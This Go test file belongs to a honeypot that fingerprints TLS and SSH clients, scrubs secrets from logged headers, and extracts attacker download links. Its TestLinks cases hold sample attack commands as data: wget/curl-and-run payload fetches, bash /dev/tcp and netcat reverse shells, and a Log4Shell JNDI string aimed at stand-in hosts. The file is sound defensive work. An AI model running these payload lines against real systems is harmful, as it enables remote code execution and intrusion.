package trap

import (
	"bufio"
	"compress/gzip"
	"context"
	"crypto/ed25519"
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"testing"
	"time"

	"golang.org/x/crypto/ssh"
)

// The example of the JA4 specification, a Chrome browser, with GREASE values added.
func TestJA4(t *testing.T) {
	info := &tls.ClientHelloInfo{
		SupportedVersions: []uint16{0x3a3a, 0x0304, 0x0303},
		CipherSuites:      []uint16{0x1a1a, 0x1301, 0x1302, 0x1303, 0xc02b, 0xc02f, 0xc02c, 0xc030, 0xcca9, 0xcca8, 0xc013, 0xc014, 0x009c, 0x009d, 0x002f, 0x0035},
		Extensions:        []uint16{0x2a2a, 0x001b, 0x0000, 0x0033, 0x0010, 0x4469, 0x0017, 0x002d, 0x000d, 0x0005, 0x0023, 0x0012, 0x002b, 0xff01, 0x000b, 0x000a, 0x0015},
		SignatureSchemes:  []tls.SignatureScheme{0x0403, 0x0804, 0x0401, 0x0503, 0x0805, 0x0501, 0x0806, 0x0601},
		SupportedProtos:   []string{"h2", "http/1.1"},
	}
	if got := ja4(info); got != "t13d1516h2_8daaf6152771_e5627efa2ab1" {
		t.Error(got)
	}
	if got := ja4(&tls.ClientHelloInfo{SupportedVersions: []uint16{0x0303}, SupportedProtos: []string{"\xab\xcd"}}); got != "t12i0000ad_000000000000_000000000000" {
		t.Error(got)
	}
}

// serveWeb runs the real web server on a real port.
func serveWeb(t *testing.T, r *rig, config *tls.Config) string {
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	web := &http.Server{Handler: r.h, ConnContext: KeepWire, ReadHeaderTimeout: 5 * time.Second}
	go func() { _ = web.Serve(Web(l, config)) }()
	t.Cleanup(func() { shut(web) })
	return l.Addr().String()
}

func (r *rig) locked() []Event {
	r.store.mu.Lock()
	defer r.store.mu.Unlock()
	return r.logged()
}

func TestHeadersKeepTheirOrderAndLoseTheirSecrets(t *testing.T) {
	r := newRig(t, 1<<22)
	addr := serveWeb(t, r, nil)
	c, err := net.Dial("tcp", addr)
	if err != nil {
		t.Fatal(err)
	}
	defer shut(c)
	in := bufio.NewReader(c)
	ask := func(raw string) {
		t.Helper()
		_, _ = io.WriteString(c, raw)
		resp, err := http.ReadResponse(in, nil)
		if err != nil {
			t.Fatal(err)
		}
		_, _ = io.Copy(io.Discard, resp.Body)
		_ = resp.Body.Close()
	}
	const first = "GET /.env HTTP/1.1\r\nhost: trap.example\r\nX-Zeta: 1\r\nuser-agent: tool/1\r\nCookie: sid=hunter2\r\nAuthorization: Basic aHVudGVyMg==\r\nX-Api-Key: hunter2\r\n" +
		"X-Odd: Bearer hunter2\r\nX-Url: https://me:hunter2@a.example/\r\nReferer: https://a.example/x?token=hunter2\r\nAccept: */*\r\n\r\n"
	ask(first)
	ask(first)                                                                                                                 // the same again is not logged twice
	ask("POST /login HTTP/1.1\r\nAccept: a\r\nHost: trap.example\r\nContent-Length: 8100\r\n\r\n" + strings.Repeat("x", 8100)) // longer than what is kept
	ask("GET /admin HTTP/1.1\r\nAccept: b\r\nHost: trap.example\r\n\r\n")
	want := [][]string{
		{"host: trap.example", "X-Zeta: 1", "user-agent", "Cookie: (removed)", "Authorization: (removed)", "X-Api-Key: (removed)", "X-Odd: (removed)", "X-Url: (removed)", "Referer: https://a.example/x", "Accept: */*"},
		nil,
		{"Accept: a", "Host: trap.example", "Content-Length"},
		{"Accept: b", "Host: trap.example"},
	}
	log := r.locked()
	if len(log) != len(want) {
		t.Fatalf("%d events", len(log))
	}
	_, port, _ := net.SplitHostPort(addr)
	for i, e := range log {
		if !reflect.DeepEqual(e.Headers, want[i]) {
			t.Errorf("request %d: %q", i, e.Headers)
		}
		if fmt.Sprint(e.Port) != port {
			t.Errorf("port %d", e.Port)
		}
	}
	if b, _ := json.Marshal(log[0]); strings.Contains(string(b), "hunter2") || strings.Contains(string(b), "aHVudGVyMg") {
		t.Errorf("a secret was logged: %s", b)
	}
	p := newPanel(t, r.dir, filepath.Join(t.TempDir(), "mark"))
	p.catchUp()
	if _, body := p.get("/api/agents/" + log[0].Visitor); !strings.Contains(body, `"headers":["Accept: b","Host: trap.example"]`) && !strings.Contains(body, `"Accept: b"`) {
		t.Error(body)
	}
}

// The trap's fake curl asks the trap itself, and those headers are its own.
func TestHeadersOfTheTrapItselfAreNotLogged(t *testing.T) {
	r := newRig(t, 1<<22)
	addr := serveWeb(t, r, nil)
	resp, err := http.Get("http://" + addr + "/shell.php?cmd=curl+localhost/.env")
	if err != nil {
		t.Fatal(err)
	}
	_ = resp.Body.Close()
	n := 0
	for _, e := range r.locked() {
		if len(e.Headers) > 0 {
			n++
		}
	}
	if n != 1 {
		t.Errorf("%d events with headers", n)
	}
}

func TestTLSClientIsRecognised(t *testing.T) {
	r := newRig(t, 1<<22)
	config, err := TLS("", "")
	if err != nil {
		t.Fatal(err)
	}
	addr := serveWeb(t, r, config)
	leaf, err := x509.ParseCertificate(config.Certificates[0].Certificate[0])
	must(t, err)
	roots := x509.NewCertPool()
	roots.AddCert(leaf)
	c := http.Client{Transport: &http.Transport{TLSClientConfig: &tls.Config{RootCAs: roots, ServerName: "web-01"}}}
	var body []byte
	for range 2 {
		resp, err := c.Get("https://" + addr + "/.env")
		if err != nil {
			t.Fatal(err)
		}
		body, _ = io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		c.CloseIdleConnections()
	}
	if !strings.Contains(string(body), "https://"+addr) {
		t.Errorf("the bait does not know that it has TLS: %s", body)
	}
	log := r.locked()
	if len(log) != 2 || !strings.HasPrefix(log[0].Print, "ja4 t13d") || log[1].Print != "" || len(log[0].Headers) == 0 {
		t.Errorf("%+v", log)
	}
	// Plain HTTP on that port gets what nginx says.
	resp, err := http.Get("http://" + addr + "/")
	if err != nil {
		t.Fatal(err)
	}
	if b, _ := io.ReadAll(resp.Body); resp.StatusCode != 400 || !strings.Contains(string(b), "sent to HTTPS port") || resp.Header.Get("Server") != "nginx" {
		t.Errorf("%d %s", resp.StatusCode, b)
	}
	_ = resp.Body.Close()
}

func TestSSHKeysAndClientAreLogged(t *testing.T) {
	r := newRig(t, 1<<22)
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer shut(l)
	known := knownHost(t, r)
	go func() { _ = r.srv.ServeSSH(l) }()
	_, private, _ := ed25519.GenerateKey(nil)
	signer, _ := ssh.NewSignerFromKey(private)
	config := &ssh.ClientConfig{User: "deploy", Auth: []ssh.AuthMethod{ssh.PublicKeys(signer), ssh.Password(deployPassword)}, HostKeyCallback: known}
	config.KeyExchanges, config.Ciphers, config.MACs = []string{"ecdh-sha2-nistp256"}, []string{"aes128-ctr", "aes256-ctr"}, []string{"hmac-sha2-256"}
	for range 2 {
		c, err := ssh.Dial("tcp", l.Addr().String(), config)
		if err != nil {
			t.Fatal(err)
		}
		must(t, c.Close())
	}
	log := r.locked()
	kinds := []string{}
	for _, e := range log {
		kinds = append(kinds, e.Type)
	}
	if !slices.Equal(kinds, []string{"key", "login", "login"}) {
		t.Fatal(kinds) // the second time the key is known
	}
	if want := "ssh-ed25519 " + ssh.FingerprintSHA256(signer.PublicKey()); log[0].Body != want || log[0].Path != "deploy" || log[0].Port == 0 {
		t.Errorf("%+v", log[0])
	}
	// The MD5 of "ecdh-sha2-nistp256,ext-info-c,kex-strict-c-v00@openssh.com;aes128-ctr,aes256-ctr;hmac-sha2-256;none".
	if want := "hassh f7d385eca0b0941257ec9f34506845af"; log[0].Print != want {
		t.Errorf("%s, want %s", log[0].Print, want)
	}
	r.store.mu.Lock()
	defer r.store.mu.Unlock()
	if v := r.store.visitors[log[0].Visitor]; v.Requests != 2 || v.Bursts > 1 || len(r.store.visitors) != 1 {
		t.Errorf("an offered key counts as something the visitor did: %+v", v)
	}
}

func TestLinks(t *testing.T) {
	for text, want := range map[string][]string{
		"cd /tmp; wget http://198.51.100.7/x86.sh; curl -O https://evil.example:8443/a?b=1&c=2; sh x": {"http://198.51.100.7/x86.sh", "https://evil.example:8443/a?b=1&c=2"},
		"bash -i >& /dev/tcp/198.51.100.7/4444 0>&1":                                                  {"198.51.100.7:4444"},
		"wget 198.51.100.7/bins.sh":                                                                   {"198.51.100.7/bins.sh"},
		"nc -e /bin/sh 198.51.100.7 9001":                                                             {"198.51.100.7:9001"},
		"tftp -g -r mips 198.51.100.7":                                                                {"198.51.100.7"},
		"${jndi:ldap://evil.example/a}":                                                               {"ldap://evil.example/a"},
		"curl http://localhost/ http://10.0.0.1/ http://db-primary.internal/ http://escrow.example/recovery": {},
		"curl http://me:pw@evil.example/x": {"http://evil.example/x"},
		"echo 198.51.100.7":                {},
	} {
		if got := findLinks(text, "escrow.example"); !slices.Equal(got, want) {
			t.Errorf("%s: %q", text, got)
		}
	}
	r := newRig(t, 1<<22)
	r.do("GET", "/?x=wget+http%3A%2F%2F198.51.100.7%2Fa", "", "192.0.2.1")
	r.do("GET", "/?x=wget+http%3A%2F%2F198.51.100.7%2Fa", "", "192.0.2.2")
	p := newPanel(t, r.dir, filepath.Join(t.TempDir(), "mark"))
	p.catchUp()
	if _, body := p.get("/api/links"); !strings.Contains(body, "http://198.51.100.7/a") || p.links["http://198.51.100.7/a"].Visitors != 2 {
		t.Error(body)
	}
	for i := range maxLinks + 10 {
		p.linksIn(&visitor{ID: "x"}, Event{T: start.Add(time.Duration(i) * time.Second), Type: "shell", Body: fmt.Sprintf("curl http://evil.example/%d", i)})
	}
	if len(p.links) > maxLinks || p.links[fmt.Sprintf("http://evil.example/%d", maxLinks+9)] == nil {
		t.Error(len(p.links))
	}
}

func TestNetworks(t *testing.T) {
	file := filepath.Join(t.TempDir(), "list.tsv.gz")
	write := func(text string) {
		f, err := os.Create(filepath.Clean(file))
		must(t, err)
		z := gzip.NewWriter(f)
		_, _ = io.WriteString(z, text)
		must(t, z.Close())
		must(t, f.Close())
	}
	n := &Networks{File: file}
	n.refresh() // none there yet
	if n.known() || (*Networks)(nil).find("192.0.2.1").Owner != "" {
		t.Error("there is no list")
	}
	write("192.0.2.0\t192.0.2.127\t64500\tDE\tEXAMPLE-ONE\n192.0.2.128\t192.0.2.255\t0\tNone\tNot routed\n198.51.100.0\t198.51.100.255\t64501\tNone\tEXAMPLE-TWO\n2001:db8::\t2001:db8:ffff:ffff:ffff:ffff:ffff:ffff\t64500\tDE\tEXAMPLE-ONE\n")
	n.refresh()
	for ip, want := range map[string]Network{
		"192.0.2.0": {"192.0.2.0", "DE", 64500, "EXAMPLE-ONE"}, "192.0.2.127": {"192.0.2.127", "DE", 64500, "EXAMPLE-ONE"}, "::ffff:192.0.2.5": {"::ffff:192.0.2.5", "DE", 64500, "EXAMPLE-ONE"},
		"192.0.2.128": {IP: "192.0.2.128"}, "192.0.1.255": {IP: "192.0.1.255"}, "198.51.100.9": {"198.51.100.9", "", 64501, "EXAMPLE-TWO"}, "203.0.113.1": {IP: "203.0.113.1"},
		"2001:db8::1": {"2001:db8::1", "DE", 64500, "EXAMPLE-ONE"}, "2001:db9::1": {IP: "2001:db9::1"}, "unknown": {IP: "unknown"},
	} {
		if got := n.find(ip); got != want {
			t.Errorf("%s: %+v", ip, got)
		}
	}
	write("nonsense\n")
	must(t, os.Chtimes(file, start, start))
	n.refresh()
	if n.find("192.0.2.1").AS != 64500 {
		t.Error("a broken file threw the good list away")
	}
}

func TestAlikeIsOnlyAHint(t *testing.T) {
	r := newRig(t, 1<<22)
	sign := func(ip, password string) {
		r.srv.login(Event{IP: ip, Method: "SSH", Print: "hassh common"}, "root", password)
	}
	key := func(ip string) {
		r.srv.note(Event{T: time.Now().UTC(), Type: "key", IP: ip, Method: "SSH", Path: "root", Body: "ssh-ed25519 SHA256:abc"})
	}
	key("192.0.2.1")
	sign("192.0.2.1", "Tr0ub4dor-and-3")
	key("192.0.2.2")
	sign("192.0.2.3", "Tr0ub4dor-and-3")
	sign("192.0.2.4", databaseBait)
	sign("192.0.2.5", databaseBait)
	p := newPanel(t, r.dir, filepath.Join(t.TempDir(), "mark"))
	p.catchUp()
	at := func(ip string) *visitor { return p.visitors[p.byIP[ip]] }
	why := map[string][]string{}
	for _, o := range p.alike(at("192.0.2.1")) {
		why[p.visitors[o.ID].IPs[0]] = o.Why
	}
	if want := map[string][]string{"192.0.2.2": {"offered the same SSH key"}, "192.0.2.3": {"tried the same unusual password"}}; !reflect.DeepEqual(why, want) {
		t.Errorf("%v", why)
	}
	if got := p.alike(at("192.0.2.4")); len(got) != 0 {
		t.Errorf("the bait's own password ties visitors together: %v", got)
	}
	if len(p.visitors) != 5 {
		t.Error("visitors were merged")
	}
}

func TestOldEventsAreDeleted(t *testing.T) {
	r := newRig(t, 1<<22)
	add := func(days int, visitor, ip, kind, claim string) {
		t.Helper()
		e := Event{T: start.AddDate(0, 0, days), Type: kind, Visitor: visitor, IP: ip, Claim: claim, Path: "/" + visitor}
		if kind == "claim" {
			e.Seed, e.Prize = 7, "db"
		}
		if err := r.store.record(e); err != nil {
			t.Fatal(err)
		}
	}
	add(0, "gone", "192.0.2.1", "probe", "")
	add(0, "claimgone", "192.0.2.2", "claim", "c1")
	add(0, "player", "192.0.2.3", "claim", "c2")
	add(0, "scanner", "192.0.2.4", "probe", "")
	add(100, "scanner", "192.0.2.4", "lure", "")
	add(100, "player", "192.0.2.3", "view", "c2")
	add(100, "new", "192.0.2.5", "probe", "")
	p := newPanel(t, r.dir, filepath.Join(t.TempDir(), "mark"))
	p.catchUp()

	if n, err := r.store.Expire(start.AddDate(0, 0, -1)); n != 0 || err != nil {
		t.Fatal(n, err)
	}
	n, err := r.store.Expire(start.AddDate(0, 0, 10))
	if n != 3 || err != nil {
		t.Fatal(n, err)
	}
	add(101, "new", "192.0.2.5", "lure", "") // the trap writes on in the new file
	b, _ := os.ReadFile(filepath.Join(r.dir, "events.jsonl"))
	if strings.Contains(string(b), "192.0.2.1\"") || strings.Contains(string(b), "192.0.2.2\"") || len(r.logged()) != 5 || r.store.size != int64(len(b)) {
		t.Errorf("%d %s", r.store.size, b)
	}
	if r.store.visitors["gone"] != nil || r.store.claims["c1"] != nil || r.store.byIP["192.0.2.1"] != "" || r.store.claims["c2"] == nil {
		t.Error("the trap remembers something else than its log")
	}
	if _, err := os.Stat(filepath.Join(r.dir, "events.jsonl.tmp")); err == nil {
		t.Error("a copy was left behind")
	}
	p.catchUp()
	again, err := Open(r.dir, 1<<22, nil)
	if err != nil {
		t.Fatal(err)
	}
	defer shut(again)
	for name, s := range map[string]*Store{"trap": again, "panel": p.Store} {
		if len(s.visitors) != 3 || s.claims["c2"] == nil || s.visitors["scanner"].Requests != 1 {
			t.Errorf("%s: %+v", name, s.visitors)
		}
	}
}

// Visitors go on while the log is written again, and nothing of theirs is lost.
func TestNothingIsLostWhileOldEventsAreDeleted(t *testing.T) {
	r := newRig(t, 1<<26)
	now := time.Now().UTC()
	for i := range 3000 {
		must(t, r.store.record(Event{T: now.AddDate(0, 0, -100), Type: "probe", Visitor: fmt.Sprint("old", i%50), IP: fmt.Sprintf("198.51.100.%d", i%50), Path: "/old"}))
	}
	ctx, stop := context.WithCancel(context.Background())
	done := make(chan int)
	go func() {
		n := 0
		for ; ctx.Err() == nil && n < 1500; n++ {
			r.srv.note(Event{T: time.Now().UTC(), Type: "probe", IP: "192.0.2.1", Path: fmt.Sprint("/", n)})
		}
		done <- n
	}()
	deleted, err := r.store.Expire(now.AddDate(0, 0, -90))
	stop()
	wrote := <-done
	if err != nil || deleted != 3000 {
		t.Fatal(deleted, err)
	}
	log := r.logged()
	if len(log) != wrote {
		t.Fatalf("%d events, wrote %d", len(log), wrote)
	}
	for i, e := range log {
		if e.Path != fmt.Sprint("/", i) {
			t.Fatalf("event %d is %s", i, e.Path)
		}
	}
}

func FuzzGreeting(f *testing.F) {
	f.Add([]byte("SSH-2.0-x\r\n\x00\x00\x00\x20\x04\x14"))
	f.Fuzz(func(t *testing.T, b []byte) { hassh(b); findLinks(string(b), "") })
}

func TestBodyDoesNotHideTheHeaders(t *testing.T) {
	r := newRig(t, 1<<22)
	c, err := net.Dial("tcp", serveWeb(t, r, nil))
	if err != nil {
		t.Fatal(err)
	}
	defer shut(c)
	body := "0\r\n\r\nPOST /x HTTP/1.1\r\nX-Fake: 1\r\n\r\n"
	_, err = fmt.Fprintf(c, "POST /x HTTP/1.1\r\nHost: trap.example\r\nX-Tool: scanner\r\nContent-Length: %d\r\n\r\n%s", len(body), body)
	must(t, err)
	resp, err := http.ReadResponse(bufio.NewReader(c), nil)
	if err != nil {
		t.Fatal(err)
	}
	defer shut(resp.Body)
	_, err = io.Copy(io.Discard, resp.Body)
	must(t, err)
	if got := r.locked()[0].Headers; !slices.Contains(got, "X-Tool: scanner") {
		t.Errorf("logged headers: %q", got)
	}
}

func TestLinksOnceAndWithIPv6(t *testing.T) {
	for text, want := range map[string][]string{
		"curl http://me:pw@198.51.100.7/x": {"http://198.51.100.7/x"},
		"wget http://[2001:db8::1]":        {"http://[2001:db8::1]"},
	} {
		if got := findLinks(text, ""); !slices.Equal(got, want) {
			t.Errorf("%s: %q, want %q", text, got, want)
		}
	}
}
